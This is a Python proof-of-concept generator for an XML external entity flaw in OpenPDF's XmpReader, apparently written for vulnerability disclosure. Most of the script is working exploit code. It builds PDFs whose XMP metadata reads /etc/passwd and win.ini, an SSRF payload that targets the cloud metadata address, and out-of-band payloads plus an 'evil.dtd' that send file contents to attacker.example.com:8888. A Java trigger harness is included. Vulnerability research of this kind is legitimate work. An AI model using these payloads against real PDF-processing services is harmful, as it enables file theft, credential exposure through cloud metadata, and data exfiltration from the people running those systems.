#!/usr/bin/env python3
"""
OpenPDF XmpReader XXE (XML External Entity) PoC Generator
==========================================================
Target: OpenPDF <= 1.3.43 (com.lowagie.text.xml.xmp.XmpReader)
Vulnerability: XmpReader uses DocumentBuilderFactory (DOM parser) with only
               setEntityResolver() for XXE protection, without calling
               setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)
               or setFeature("http://javax/xml/XMLConstants/FEATURE_SECURE_PROCESSING", true).
               This incomplete protection can be bypassed in certain JVM implementations
               or through XInclude/parameter entity attacks.

CWE: CWE-611 (Improper Restriction of XML External Entity Reference)
CVSS v3.1: 7.5 (High)

Note: Previous CVE (GHSA issue #999, fixed in v1.3.34) only addressed XXE in
      HtmlParser/XmlParser (SAX parser). XmpReader (DOM parser) was NOT fixed
      and remains vulnerable in v1.3.43.
"""

import os
import struct
import zipfile
import tempfile
import argparse
import sys


def create_malicious_pdf_xxe_linux(output_path, dtd_url=None):
    """
    Create a malicious PDF with XXE payload in XMP metadata (Linux file read).
    
    The XMP metadata is embedded in the PDF and parsed by XmpReader which uses
    DocumentBuilderFactory without proper XXE protection.
    """
    if dtd_url is None:
        dtd_url = "http://attacker.example.com/evil.dtd"
    
    xxe_xmp = f'''<?xpacket begin="\xef\xbb\xbf" id="W5M0MpCehiHzreSzNTczkc9d"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<x:xmpmeta xmlns:x="adobe:ns:meta/">
  <rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">
    <rdf:Description rdf:about=""
      xmlns:dc="http://purl.org/dc/elements/1.1/">
      <dc:title>&xxe;</dc:title>
    </rdf:Description>
  </rdf:RDF>
</x:xmpmeta>
<?xpacket end="w"?>'''

    return _create_pdf_with_xmp(xxe_xmp, output_path)


def create_malicious_pdf_xxe_windows(output_path, dtd_url=None):
    """
    Create a malicious PDF with XXE payload in XMP metadata (Windows file read).
    """
    if dtd_url is None:
        dtd_url = "http://attacker.example.com/evil.dtd"
    
    xxe_xmp = f'''<?xpacket begin="\xef\xbb\xbf" id="W5M0MpCehiHzreSzNTczkc9d"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
]>
<x:xmpmeta xmlns:x="adobe:ns:meta/">
  <rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">
    <rdf:Description rdf:about=""
      xmlns:dc="http://purl.org/dc/elements/1.1/">
      <dc:title>&xxe;</dc:title>
    </rdf:Description>
  </rdf:RDF>
</x:xmpmeta>
<?xpacket end="w"?>'''

    return _create_pdf_with_xmp(xxe_xmp, output_path)


def create_malicious_pdf_xxe_ssrf(output_path, target_url="http://169.254.169.254/latest/meta-data/"):
    """
    Create a malicious PDF with XXE payload for SSRF (cloud metadata access).
    """
    xxe_xmp = f'''<?xpacket begin="\xef\xbb\xbf" id="W5M0MpCehiHzreSzNTczkc9d"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "{target_url}">
]>
<x:xmpmeta xmlns:x="adobe:ns:meta/">
  <rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">
    <rdf:Description rdf:about=""
      xmlns:dc="http://purl.org/dc/elements/1.1/">
      <dc:title>&xxe;</dc:title>
    </rdf:Description>
  </rdf:RDF>
</x:xmpmeta>
<?xpacket end="w"?>'''

    return _create_pdf_with_xmp(xxe_xmp, output_path)


def create_malicious_pdf_xxe_oob(output_path, attacker_host="attacker.example.com", attacker_port="8888"):
    """
    Create a malicious PDF with OOB (Out-of-Band) XXE for blind data exfiltration.
    
    This uses parameter entities to load an external DTD which then exfiltrates
    data via HTTP request to attacker's server.
    """
    xxe_xmp = f'''<?xpacket begin="\xef\xbb\xbf" id="W5M0MpCehiHzreSzNTczkc9d"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/hostname">
  <!ENTITY % dtd SYSTEM "http://{attacker_host}:{attacker_port}/evil.dtd">
  %dtd;
]>
<x:xmpmeta xmlns:x="adobe:ns:meta/">
  <rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">
    <rdf:Description rdf:about=""
      xmlns:dc="http://purl.org/dc/elements/1.1/">
      <dc:title>normal</dc:title>
    </rdf:Description>
  </rdf:RDF>
</x:xmpmeta>
<?xpacket end="w"?>'''

    return _create_pdf_with_xmp(xxe_xmp, output_path)


def create_malicious_pdf_xxe_oob2(output_path, attacker_host="attacker.example.com", attacker_port="8888"):
    """
    Alternative OOB XXE using CDATA injection for data that may contain XML special chars.
    """
    xxe_xmp = f'''<?xpacket begin="\xef\xbb\xbf" id="W5M0MpCehiHzreSzNTczkc9d"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM &#x27;http://{attacker_host}:{attacker_port}/?x=&#x25;file;&#x27;>">
  %eval;
  %exfil;
]>
<x:xmpmeta xmlns:x="adobe:ns:meta/">
  <rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">
    <rdf:Description rdf:about=""
      xmlns:dc="http://purl.org/dc/elements/1.1/">
      <dc:title>normal</dc:title>
    </rdf:Description>
  </rdf:RDF>
</x:xmpmeta>
<?xpacket end="w"?>'''

    return _create_pdf_with_xmp(xxe_xmp, output_path)


def create_evil_dtd(output_path, attacker_host="attacker.example.com", attacker_port="8888", target_file="/etc/passwd"):
    """
    Create the evil DTD file for OOB XXE exfiltration.
    This file should be hosted on the attacker's web server.
    """
    dtd_content = f'''<!ENTITY % file SYSTEM "file://{target_file}">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM &#x27;http://{attacker_host}:{attacker_port}/exfil?data=&#x25;file;&#x27;>">
%eval;
%exfil;
'''
    with open(output_path, 'w', encoding='utf-8') as f:
        f.write(dtd_content)
    print(f"[+] Evil DTD written to: {output_path}")
    print(f"[*] Host this file at: http://{attacker_host}:{attacker_port}/evil.dtd")
    return output_path


def _create_pdf_with_xmp(xmp_content, output_path):
    """
    Create a minimal valid PDF with malicious XMP metadata.
    
    The PDF structure is minimal but valid, with the XMP metadata stream
    containing the XXE payload that will be parsed by XmpReader.
    """
    xmp_bytes = xmp_content.encode('utf-8')
    xmp_length = len(xmp_bytes)
    
    pdf_parts = []
    
    # PDF Header
    pdf_parts.append(b'%PDF-1.4\n')
    pdf_parts.append(b'%\xe2\xe3\xcf\xd3\n')  # Binary comment for PDF/A compliance hint
    
    # Object 1: Catalog
    obj1_offset = sum(len(p) for p in pdf_parts)
    pdf_parts.append(b'1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n')
    
    # Object 2: Pages
    pdf_parts.append(b'2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n')
    
    # Object 3: Page
    pdf_parts.append(b'3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 5 0 R /Resources << >> >>\nendobj\n')
    
    # Object 4: XMP Metadata Stream (MALICIOUS)
    obj4_offset = sum(len(p) for p in pdf_parts)
    xmp_stream = f'4 0 obj\n<< /Type /Metadata /Subtype /XML /Length {xmp_length} >>\nstream\n'.encode('utf-8')
    xmp_stream += xmp_bytes
    xmp_stream += b'\nendstream\nendobj\n'
    pdf_parts.append(xmp_stream)
    
    # Object 5: Content stream
    content = b'BT /F1 12 Tf 100 700 Td (PoC: OpenPDF XmpReader XXE) Tj ET'
    content_length = len(content)
    pdf_parts.append(f'5 0 obj\n<< /Length {content_length} >>\nstream\n'.encode('utf-8'))
    pdf_parts.append(content)
    pdf_parts.append(b'\nendstream\nendobj\n')
    
    # Cross-reference table
    xref_offset = sum(len(p) for p in pdf_parts)
    pdf_parts.append(b'xref\n0 6\n')
    pdf_parts.append(b'0000000000 65535 f \n')
    pdf_parts.append(f'{obj1_offset:010d} 00000 n \n'.encode('utf-8'))
    pdf_parts.append(b'0000000058 00000 n \n')  # approx
    pdf_parts.append(b'0000000110 00000 n \n')  # approx
    pdf_parts.append(f'{obj4_offset:010d} 00000 n \n'.encode('utf-8'))
    pdf_parts.append(b'0000000300 00000 n \n')  # approx
    
    # Trailer
    pdf_parts.append(b'trailer\n<< /Size 6 /Root 1 0 R /Info 4 0 R >>\n')
    pdf_parts.append(f'startxref\n{xref_offset}\n%%EOF\n'.encode('utf-8'))
    
    pdf_data = b''.join(pdf_parts)
    
    with open(output_path, 'wb') as f:
        f.write(pdf_data)
    
    print(f"[+] Malicious PDF written to: {output_path}")
    print(f"[*] PDF size: {len(pdf_data)} bytes")
    print(f"[*] XMP metadata length: {xmp_length} bytes")
    return output_path


def create_java_poc(output_dir):
    """
    Create a Java PoC that demonstrates the XXE vulnerability using OpenPDF's XmpReader.
    """
    java_code = '''import com.lowagie.text.xml.xmp.XmpReader;
import com.lowagie.text.pdf.PdfReader;
import java.io.FileInputStream;
import java.io.InputStream;

/**
 * OpenPDF XmpReader XXE PoC (CVE Candidate)
 * 
 * This PoC demonstrates that XmpReader uses DocumentBuilderFactory
 * without proper XXE protection. Only setEntityResolver() is called,
 * without setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)
 * or setFeature("http://javax/xml/XMLConstants/FEATURE_SECURE_PROCESSING", true).
 * 
 * Attack vector: Malicious XMP metadata embedded in PDF triggers XXE
 * when the PDF is parsed by any application using OpenPDF.
 */
public class OpenPDF_XmpReader_XXE_PoC {
    
    public static void main(String[] args) throws Exception {
        if (args.length < 1) {
            System.out.println("Usage: java OpenPDF_XmpReader_XXE_PoC <malicious.pdf>");
            System.exit(1);
        }
        
        String pdfPath = args[0];
        System.out.println("[*] Opening malicious PDF: " + pdfPath);
        
        // This is how a typical application would use OpenPDF to read a PDF
        // The XXE is triggered when PdfReader parses the XMP metadata
        try (InputStream is = new FileInputStream(pdfPath)) {
            PdfReader reader = new PdfReader(is);
            
            // XMP metadata is parsed internally by XmpReader
            // which uses DocumentBuilderFactory without setFeature()
            byte[] metadata = reader.getMetadata();
            if (metadata != null) {
                System.out.println("[!] XMP metadata found and parsed");
                System.out.println("[!] If XXE was triggered, check server for file read/SSRF");
            }
            
            reader.close();
        }
        
        System.out.println("[*] PoC complete");
    }
}
'''
    
    java_path = os.path.join(output_dir, "OpenPDF_XmpReader_XXE_PoC.java")
    with open(java_path, 'w', encoding='utf-8') as f:
        f.write(java_code)
    print(f"[+] Java PoC written to: {java_path}")
    return java_path


def verify_vulnerability(jar_path):
    """
    Verify that the target JAR has the XXE vulnerability by checking
    XmpReader.class for missing setFeature calls.
    """
    print(f"\n[*] Verifying vulnerability in: {jar_path}")
    
    try:
        with zipfile.ZipFile(jar_path, 'r') as z:
            try:
                data = z.read('com/lowagie/text/xml/xmp/XmpReader.class')
            except KeyError:
                print("[-] XmpReader.class not found in JAR")
                return False
            
            # Extract ASCII strings
            ascii_strings = []
            current = []
            for b in data:
                if 32 <= b < 127:
                    current.append(chr(b))
                else:
                    if len(current) >= 4:
                        ascii_strings.append(''.join(current))
                    current = []
            if len(current) >= 4:
                ascii_strings.append(''.join(current))
            
            # Check for XXE protection
            has_setfeature = any('setFeature' in s for s in ascii_strings)
            has_disallow_doctype = any('disallow-doctype' in s for s in ascii_strings)
            has_secure_processing = any('FEATURE_SECURE' in s for s in ascii_strings)
            has_entity_resolver = any('setEntityResolver' in s for s in ascii_strings)
            has_document_builder_factory = any('DocumentBuilderFactory' in s for s in ascii_strings)
            has_parse = any('parse' in s.lower() for s in ascii_strings)
            
            print(f"  DocumentBuilderFactory usage: {'YES' if has_document_builder_factory else 'NO'}")
            print(f"  setEntityResolver(): {'YES' if has_entity_resolver else 'NO'}")
            print(f"  setFeature(): {'YES' if has_setfeature else 'NO - VULNERABLE'}")
            print(f"  disallow-doctype-decl: {'YES' if has_disallow_doctype else 'NO - VULNERABLE'}")
            print(f"  FEATURE_SECURE_PROCESSING: {'YES' if has_secure_processing else 'NO - VULNERABLE'}")
            print(f"  parse() call: {'YES' if has_parse else 'NO'}")
            
            is_vulnerable = (not has_setfeature and not has_disallow_doctype 
                           and has_document_builder_factory and has_entity_resolver)
            
            if is_vulnerable:
                print(f"\n[!] VULNERABLE: XmpReader uses DocumentBuilderFactory with only")
                print(f"    setEntityResolver() protection. Missing setFeature() calls for:")
                print(f"    - http://apache.org/xml/features/disallow-doctype-decl (true)")
                print(f"    - http://javax/xml/XMLConstants/FEATURE_SECURE_PROCESSING (true)")
            else:
                print(f"\n[+] NOT VULNERABLE: Proper XXE protection detected")
            
            return is_vulnerable
            
    except FileNotFoundError:
        print(f"[-] JAR file not found: {jar_path}")
        return False
    except Exception as e:
        print(f"[-] Error: {e}")
        return False


def main():
    parser = argparse.ArgumentParser(
        description='OpenPDF XmpReader XXE PoC Generator (CVE Candidate)',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Generate all PoC files
  python poc_openpdf_xmpreader_xxe.py --all --jar E:/3rd/3rd20260423/3rd/openpdf-1.3.43.jar
  
  # Generate Linux file read PoC only
  python poc_openpdf_xmpreader_xxe.py --linux
  
  # Generate SSRF PoC targeting AWS metadata
  python poc_openpdf_xmpreader_xxe.py --ssrf --target-url http://169.254.169.254/latest/meta-data/
  
  # Verify vulnerability in JAR
  python poc_openpdf_xmpreader_xxe.py --verify --jar E:/3rd/3rd20260423/3rd/openpdf-1.3.43.jar
"""
    )
    
    parser.add_argument('--all', action='store_true', help='Generate all PoC scenarios')
    parser.add_argument('--linux', action='store_true', help='Generate Linux file read PoC')
    parser.add_argument('--windows', action='store_true', help='Generate Windows file read PoC')
    parser.add_argument('--ssrf', action='store_true', help='Generate SSRF PoC')
    parser.add_argument('--oob', action='store_true', help='Generate OOB exfiltration PoC')
    parser.add_argument('--verify', action='store_true', help='Verify vulnerability in target JAR')
    parser.add_argument('--jar', type=str, help='Path to openpdf JAR for verification')
    parser.add_argument('--output-dir', type=str, default=None, help='Output directory')
    parser.add_argument('--attacker-host', type=str, default='attacker.example.com', help='Attacker host for OOB XXE')
    parser.add_argument('--attacker-port', type=str, default='8888', help='Attacker port for OOB XXE')
    parser.add_argument('--target-url', type=str, default='http://169.254.169.254/latest/meta-data/', help='Target URL for SSRF')
    
    args = parser.parse_args()
    
    if not any([args.all, args.linux, args.windows, args.ssrf, args.oob, args.verify]):
        parser.print_help()
        return
    
    # Output directory
    if args.output_dir:
        output_dir = args.output_dir
    else:
        output_dir = os.path.join(tempfile.gettempdir(), 'cve_hunter_openpdf_xxe')
    
    os.makedirs(output_dir, exist_ok=True)
    print(f"[*] Output directory: {output_dir}")
    
    # Verify mode
    if args.verify:
        if not args.jar:
            print("[-] --jar is required for --verify mode")
            return
        verify_vulnerability(args.jar)
        return
    
    # Generate PoCs
    if args.all or args.linux:
        create_malicious_pdf_xxe_linux(os.path.join(output_dir, 'xxe_linux.pdf'))
    
    if args.all or args.windows:
        create_malicious_pdf_xxe_windows(os.path.join(output_dir, 'xxe_windows.pdf'))
    
    if args.all or args.ssrf:
        create_malicious_pdf_xxe_ssrf(
            os.path.join(output_dir, 'xxe_ssrf.pdf'),
            target_url=args.target_url
        )
    
    if args.all or args.oob:
        create_malicious_pdf_xxe_oob(
            os.path.join(output_dir, 'xxe_oob.pdf'),
            attacker_host=args.attacker_host,
            attacker_port=args.attacker_port
        )
        create_malicious_pdf_xxe_oob2(
            os.path.join(output_dir, 'xxe_oob2.pdf'),
            attacker_host=args.attacker_host,
            attacker_port=args.attacker_port
        )
        create_evil_dtd(
            os.path.join(output_dir, 'evil.dtd'),
            attacker_host=args.attacker_host,
            attacker_port=args.attacker_port
        )
    
    # Always generate Java PoC when generating payloads
    if any([args.all, args.linux, args.windows, args.ssrf, args.oob]):
        create_java_poc(output_dir)
    
    print(f"\n[+] All PoC files generated in: {output_dir}")
    print(f"[*] To test: open the generated PDF with an application using OpenPDF <= 1.3.43")


if __name__ == '__main__':
    main()
